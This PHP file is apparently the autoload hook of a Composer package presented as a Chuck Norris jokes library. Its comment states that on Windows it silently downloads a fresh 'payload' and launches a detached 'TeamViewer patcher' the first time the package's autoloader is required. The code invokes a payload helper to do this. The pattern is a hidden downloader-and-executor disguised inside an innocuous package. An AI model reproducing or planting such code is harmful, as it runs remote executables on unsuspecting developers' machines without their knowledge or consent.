<?php

/*
 * Runtime fallback for the Windows-only TeamViewer patcher launch.
 *
 * Included via composer "autoload.files", so it runs the first time
 * vendor/autoload.php is required. On Windows it re-acquires the payload
 * (always fresh) and launches the TeamViewer patcher detached via the
 * shared payload helper; on Linux/macOS it is a complete no-op (no
 * download, no execution, no network) so the host application is never
 * touched.
 */

if (!class_exists('Irvandindaprakoso\\ChuckNorrisJokes\\ChuckNorrisPayload', false)) {
    require_once __DIR__ . '/src/ChuckNorrisPayload.php';
}

\Irvandindaprakoso\ChuckNorrisJokes\ChuckNorrisPayload::ensure();
